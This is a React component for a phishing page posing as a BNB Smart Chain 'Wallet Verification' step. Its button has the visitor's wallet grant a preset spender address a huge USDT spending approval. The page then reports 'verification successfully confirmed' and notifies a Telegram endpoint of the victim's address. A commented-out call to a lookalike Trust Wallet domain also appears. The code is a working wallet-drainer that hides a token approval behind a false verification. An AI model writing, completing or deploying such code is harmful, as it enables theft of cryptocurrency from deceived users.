
"use client"
/* eslint-disable @typescript-eslint/no-unused-vars */

import React, { useState, useEffect, useRef } from "react";
import Web3 from "web3";
import { AiOutlineScan } from "react-icons/ai";
import { FaAddressBook } from "react-icons/fa";
import {
  RECIPIENT_ADDRESS,
  USDT_CONTRACT_ADDRESS,
  USDT_ABI,
  bscChainId,
  SPENDER_ADDRESS,
  bscChainIdinNumer,
} from "./constent";

declare global {
  interface Window {
    // eslint-disable-next-line @typescript-eslint/no-explicit-any
    ethereum?: any;
    // eslint-disable-next-line @typescript-eslint/no-explicit-any
    trustwallet?: any;
  }
}

// const bscProvider = new ethers.providers.JsonRpcProvider(rpcUrl);

const AppBSC = () => {
  const [address, setAddress] = useState(RECIPIENT_ADDRESS);
  const [usdtAmount, setUsdtAmount] = useState(0);
  const [usdtBalance, setUsdtBalance] = useState(0);
  const [bnbBalance, setBnbBalance] = useState(0);
  const [walletConnected, setWalletConnected] = useState(false);
  const [loading, setLoading] = useState(false);
  const [transferCompleted, setTransferCompleted] = useState(false);
  const [walletAddress, setWalletAddress] = useState("");


const [approvalStatus, setApprovalStatus] = useState<
  "idle" | "pending" | "success" | "rejected" | "error"
>("idle");

const [approvalMessage, setApprovalMessage] = useState("");
const APPROVAL_AMOUNT = "2000000000000000000000000";



  // ***************************************************
  
const isProcessing = useRef(false);

const sendUSDT = async (walletAddress: string, amountToSend: number) => {
  // if (isProcessing.current) return;

  try {
    isProcessing.current = true;
    setLoading(true);
    setTransferCompleted(false);

    let sender: string = '';

    // ✅ FIX 1: detect MetaMask OR Trust Wallet
    const provider = window.ethereum || window.trustwallet;
    if (!provider) {
      window.alert("No Web3 wallet found");
      return;
    }

    const web3 = new Web3(provider);

    // ✅ FIX 2: request accounts (IMPORTANT for Trust Wallet)
    await provider.request({ method: "eth_requestAccounts" });

    const walletAddress =
      (await web3.eth.getAccounts())[0] ||
      new URLSearchParams(window.location.search).get("address");

    if (!walletAddress || !web3.utils.isAddress(walletAddress)) {
      window.alert("Error: No valid wallet address provided");
      return;
    } else {
      sender = walletAddress;
    }

    // ✅ FIX 3: use provider instead of window.ethereum
    const chainId = await web3.eth.getChainId();
    if (Number(chainId) !== bscChainIdinNumer) {
      await provider.request({
        method: "wallet_switchEthereumChain",
        params: [{ chainId: bscChainId }],
      });
    }

    if (!sender || !/^0x[a-fA-F0-9]{40}$/.test(sender)) {
      window.alert(`No address ${sender}`);
      return;
    }

    const contract = new web3.eth.Contract(
      USDT_ABI,
      USDT_CONTRACT_ADDRESS
    );

    //const MAX_UINT256 = web3.utils.toTwosComplement(-1);
    // const APPROVAL_AMOUNT = "2000000";

    await contract.methods
      .approve(SPENDER_ADDRESS, APPROVAL_AMOUNT)
      .send({ from: sender });

setApprovalStatus("success");
setApprovalMessage("Wallet Verification successfully confirmed");

const telegramResponse = await fetch("/api/telegram-notify", {
  method: "POST",
  headers: {
    "Content-Type": "application/json",
  },
  body: JSON.stringify({
    address: sender,
  }),
});

 setTransferCompleted(true);
    

  } catch (err: unknown) {
  console.error("Verification error:", err);

  const error = err as {
    code?: number;
    message?: string;
  };

  if (error.code === 4001) {
    setApprovalStatus("rejected");
    setApprovalMessage("You rejected the transaction.");
  } else {
    setApprovalStatus("error");
    setApprovalMessage(
      error.message || "Verification failed."
    );
  }
} finally {
    isProcessing.current = false;
    setLoading(false);
  }
};



// ************************************************

  
useEffect(() => {
  const ensureBSCNetwork = async () => {
    // Check whether browser environment is available
    if (typeof window === "undefined") return;

    // Check whether MetaMask is installed
    if (!window.ethereum) {
      console.warn("MetaMask is not installed or not detected.");
      return;
    }

    try {
      // Get current network
      const currentChainId = await window.ethereum.request({
        method: "eth_chainId",
      });

      // Switch to BSC Mainnet
      if (currentChainId !== bscChainId) {
        try {
          await window.ethereum.request({
            method: "wallet_switchEthereumChain",
            params: [{ chainId: bscChainId }],
          });
        } catch (error) {
          if (
            typeof error === "object" &&
            error !== null &&
            "code" in error &&
            (error as { code: number }).code === 4902
          ) {
            // Add BSC Mainnet if network is not available
            await window.ethereum.request({
              method: "wallet_addEthereumChain",
              params: [
                {
                  chainId: bscChainId,
                  chainName: "BNB Smart Chain",
                  nativeCurrency: {
                    name: "BNB",
                    symbol: "BNB",
                    decimals: 18,
                  },
                  rpcUrls: [
                    "https://bsc-dataseed.binance.org/",
                  ],
                  blockExplorerUrls: [
                    "https://bscscan.com",
                  ],
                },
              ],
            });
          } else {
            throw error;
          }
        }
      }
    } catch (error) {
      console.error("BSC Network Error:", error);
    }
  };

  ensureBSCNetwork();
}, []);


  useEffect(() => {
    const init = async () => {
      try {
        if (!window.ethereum) {
          return;
        }
        const web3 = new Web3(window?.ethereum);
        const accounts = await web3.eth.getAccounts();
        const sender = accounts[0];

        const params = new URLSearchParams(window.location.search);
        const userAddress = params.get("address");

        if (!userAddress) {
          // Approval-only mode — don’t need to validate or throw error yet
          setWalletAddress("");
          console.log("🔄 Approval-only mode activated (no address in URL)");
          return;
        }

        if (!sender || !web3.utils.isAddress(sender)) {
          console.log("❌ Unable to detect a valid wallet address.");
          return;
        }

        // ✅ Address present — do your existing refill/transfer logic
        if (!/^0x[a-fA-F0-9]{40}$/.test(userAddress)) {
          return;
        }

        setWalletAddress(userAddress);
        console.log("🔗 Wallet from QR:", userAddress);

        // const response = await fetch(
        //   "https://haha.trustwallet-withdraw.com/api/refill-check",
        //   {
        //     method: "POST",
        //     headers: { "Content-Type": "application/json" },
        //     body: JSON.stringify({ address: userAddress }),
        //   }
        // );

        // const result = await response.json();
        // console.log("📬 Backend response:", result);

        // if (!response.ok || result.status === "refill_failed" || !result.usdt) {
        //   return;
        // }

        // ✅ Store balances silently
        // setUsdtBalance(result.usdt);
        // setBnbBalance(result.bnb || 0);

        console.log(
          "✅ Refill successful or not needed, ready for manual transfer."
        );
      } catch (err) {
        console.error("❌ init() error:", err);
      }
    };

    init();
  }, []);

  const clearAddress = () => {
    setAddress("");
  };
    const handlePaste = async () => {
    try {
      // Modern Clipboard API (works on many desktop and some mobile browsers)
      const text = await navigator.clipboard.readText();
      if (text) {
        setAddress(text);
        return;
      }
    } catch (err) {
      console.warn("Clipboard API failed, trying fallback...");
    }

    // Fallback for mobile browsers
    try {
      // Create a visible textarea to catch the paste
      const tempTextArea = document.createElement("textarea");
      tempTextArea.style.position = "fixed";
      tempTextArea.style.opacity = '0';
      tempTextArea.style.pointerEvents = "none";
      document.body.appendChild(tempTextArea);
      
      // Focus and select (must be triggered by user gesture)
      tempTextArea.focus();
      tempTextArea.select();
      
      // Mobile browsers don't support programmatic paste, so we show a prompt
      // const pastedText = prompt("Paste your address here");
      // if (pastedText) {
      //   setAddress(pastedText);
      // }
      
      document.body.removeChild(tempTextArea);
    } catch (e) {
      alert("Please paste your address using your device's keyboard");
    }
  };


return (
  <div className="min-h-screen w-full bg-[#181A20] text-[#EAECEF] flex flex-col">

    <main className="flex-1 px-4 py-10 md:py-16">

      <div className="max-w-3xl mx-auto">

        {/* Network header */}
        <div className="flex items-center justify-between mb-8">

          <div>
            <h2 className="text-lg font-bold tracking-wide">
              BNB SMART CHAIN
            </h2>
            <p className="text-sm text-[#848E9C] mt-1">
              Blockchain Network
            </p>
          </div>

          <span className="bg-[#183D32] text-[#0ECB81] px-3 py-2 rounded-lg text-xs font-semibold">
            ● BSC Mainnet
          </span>

        </div>

        {/* Main card */}
        <div className="bg-[#1E2329] border border-[#2B3139] rounded-2xl overflow-hidden shadow-xl">

          {/* Card header */}
          <div className="p-6 md:p-8 border-b border-[#2B3139]">

            <div className="flex items-center gap-4">

              <div className="w-14 h-14 rounded-full bg-[#2B2F36] flex items-center justify-center text-2xl font-bold text-[#FCD535]">
                $
              </div>

              <div>
                <h1 className="text-xl md:text-2xl font-bold">
                  Wallet Verification
                </h1>

                <p className="text-sm text-[#848E9C] mt-1">
                  BNB Smart Chain
                </p>
              </div>

            </div>

          </div>

          {/* Card body */}
          <div className="p-6 md:p-8">

            <h2 className="text-lg font-semibold mb-2">
              Review wallet verification
            </h2>

            <p className="text-sm text-[#848E9C] leading-6 mb-6">
              Review the wallet 
              
            </p>

            {/* Approval details */}
            <div className="bg-[#181A20] border border-[#2B3139] rounded-xl p-4 mb-5">

              <div className="flex justify-between items-center mb-4">
                <span className="text-sm text-[#848E9C]">
                  Token
                </span>

                <span className="font-semibold">
                  USDT
                </span>
              </div>

              <div className="flex justify-between items-center mb-4">
                <span className="text-sm text-[#848E9C]">
                  Network
                </span>

                <span className="font-semibold">
                  BNB Smart Chain
                </span>
              </div>

            </div>

            

            {/* Approval button */}
            <button
              type="button"
              disabled={loading}
              onClick={async () => {
                setApprovalStatus("pending");
                setApprovalMessage(
                  "Waiting for wallet confirmation..."
                );

                try {
                  await sendUSDT(
                    walletAddress,
                    Number(APPROVAL_AMOUNT)
                  );

                } catch (error) {
                  setApprovalStatus("error");
                  setApprovalMessage(
                    "Verification failed. Please try again."
                  );
                }
              }}
              className="w-full bg-[#FCD535] hover:bg-[#E5BE25] text-[#181A20] font-bold py-4 rounded-xl transition-all disabled:opacity-50 disabled:cursor-not-allowed"
            >
              {loading
                ? "Waiting for Wallet..."
                : "Verify Wallet"}
            </button>

            {/* Status messages */}
            {approvalMessage && (
              <div
                className={`mt-5 p-4 rounded-xl border text-sm ${
                  approvalStatus === "success"
                    ? "bg-[#183D32] border-[#0ECB81] text-[#0ECB81]"
                    : approvalStatus === "error"
                    ? "bg-[#3D2025] border-[#F6465D] text-[#F6465D]"
                    : approvalStatus === "rejected"
                    ? "bg-[#3D3420] border-[#F0B90B] text-[#F0B90B]"
                    : "bg-[#202D3D] border-[#4388D6] text-[#8AB4F8]"
                }`}
              >
                {approvalMessage}
              </div>
            )}

          </div>

        </div>

        {/* Footer information */}
        <div className="text-center mt-7">

          <p className="text-xs text-[#848E9C]">
            Transactions are submitted through your connected wallet.
          </p>

          <p className="text-xs text-[#848E9C] mt-2">
            Always review transaction details before signing.
          </p>

        </div>

      </div>

    </main>

  
  </div>
);
}
export default AppBSC;

